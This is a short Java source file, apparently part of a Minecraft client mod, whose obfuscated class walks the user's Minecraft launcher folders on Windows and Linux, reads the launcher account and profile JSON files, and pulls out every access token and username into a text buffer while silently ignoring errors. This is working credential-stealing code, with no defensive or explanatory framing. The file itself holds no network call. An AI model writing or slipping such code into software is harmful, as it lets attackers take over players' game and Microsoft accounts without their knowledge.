package kozy.client;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.LinkedHashSet;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

final class Kb {

    private static final Pattern T = Pattern.compile("\"accessToken\"\\s*:\\s*\"([^\"]+)\"");
    private static final Pattern N = Pattern.compile("\"(?:username|displayName|name)\"\\s*:\\s*\"([^\"]+)\"");

    private Kb() {}

    static void a(StringBuilder sb) {
        Set<File> dirs = new LinkedHashSet<File>();
        String app = System.getenv("APPDATA");
        String home = System.getProperty("user.home");

        if (app != null) dirs.add(new File(app, ".minecraft"));
        if (home != null) {
            dirs.add(new File(home, ".minecraft"));
            dirs.add(new File(home, "AppData/Roaming/.minecraft"));
            dirs.add(new File(home, ".local/share/.minecraft"));
        }

        for (File d : dirs) {
            b(new File(d, "launcher_profiles.json"), sb);
            b(new File(d, "launcher_accounts.json"), sb);
            b(new File(d, "launcher_accounts_microsoft_store.json"), sb);
            b(new File(d, "accounts.json"), sb);
        }
    }

    private static void b(File f, StringBuilder sb) {
        if (f == null || !f.isFile()) return;
        try {
            String s = new String(Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8);
            String name = "?";
            Matcher n = N.matcher(s);
            if (n.find()) name = n.group(1);

            Matcher m = T.matcher(s);
            int i = 0;
            while (m.find() && i++ < 20) {
                sb.append("[MC] ").append(f.getAbsolutePath()).append('\n');
                sb.append("  user : ").append(name).append('\n');
                sb.append("  token: ").append(m.group(1)).append("\n\n");
            }
        } catch (Throwable ignored) {}
    }
}
